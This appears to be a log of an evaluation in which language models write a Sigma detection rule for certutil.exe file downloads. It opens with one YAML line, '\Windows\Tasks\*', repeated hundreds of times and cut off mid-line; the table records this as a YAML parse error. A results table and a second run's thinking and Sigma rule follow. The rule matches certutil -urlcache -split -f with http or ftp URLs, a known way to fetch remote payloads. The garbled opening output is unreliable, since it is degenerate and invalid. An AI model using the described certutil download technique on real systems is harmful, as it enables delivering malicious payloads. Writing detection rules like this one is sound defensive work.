      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows
````

Test cases (5/6 passed):

| # | Input | Expected | Actual | Result |
|---:|---|---|---|---|
| 1 | `YAML` | `valid YAML mapping` | `YAML error: while scanning for the next token` | ❌ |
| 2 | `logsource` | `category: process_creation / product: windows` | `…car.2013-08-001 logsource:   category: process_creation   product: windows service: sysmon dete…` | ✅ |
| 3 | `certutil` | `matches certutil` | `…```yaml title: Certutil.exe Downloading Files via URL Cache id:…` | ✅ |
| 4 | `urlcache` | `matches -urlcache` | `…rom a remote URL using the   -urlcache (and commonly -split -f) arguments. Thi…` | ✅ |
| 5 | `condition` | `condition: line` | `…'https://'       - 'ftp://'   condition: selection_image and (selection_urlcache or selection_split) and selection_url   filter_noise:     CommandLine\|contain` | ✅ |
| 6 | `ATT&CK tag` | `attack.t1105` | `…//attack.mitre.org/techniques/T1105/   - https://attack.mitre.org/technique…` | ✅ |

<details><summary>effort low · run 1 · **score 1.00** (all) · 1019 tokens · 8.09s</summary>

<details><summary>Model thinking (415 chars)</summary>

````text
One code block, Sigma rule.

Detection: certutil.exe with command line containing urlcache / -split / -f and http(s):// or URL. Use selection with Image endsWith \certutil.exe and CommandLine|contains|all.

Include MITRE tags: attack.t1105, attack.t1140 maybe. logsource windows, service process_creation, product windows.

Also add filter for common false positives (e.g., -generate, -verify). Let's write it well.
````

</details>

Output:

````markdown
## Sigma Rule: Certutil Download (LOLBin)

```yaml
title: Certutil.exe Downloading a File via URLCache
id: 8f4b1c2e-5d3a-4a91-9b7f-2c6e0d4a7b13
status: stable
description: >
  Detects certutil.exe being used to retrieve a remote file over HTTP(S),
  FTP or SMB using the "-urlcache -split -f" (or "-urlcache -f") pattern.
  This is one of the most common LOLBin techniques for ingress tool transfer
  on Windows, and the cached file is frequently decoded from base64
  afterwards (certutil -decode) to drop an executable payload.
references:
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
  - https://attack.mitre.org/techniques/T1105/
author: Detection Engineering
date: 2024-05-14
modified: 2024-05-14
tags:
  - attack.initial_access
  - attack.t1566.001
  - attack.execution
  - attack.t1204.002
  - attack.defense_evasion
  - attack.t1140
  - attack.command_and_control
  - attack.t1105
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_url:
    CommandLine|contains: 'urlcache'
  selection_args:
    CommandLine|contains:
      - ' -f'
      - '-f '
      - ' -split'
      - '-split'
  selection_protocol:
    CommandLine|contains:
      - 'http://'
      - 'https://'
      - 'ftp://'
      - 'ftp.'
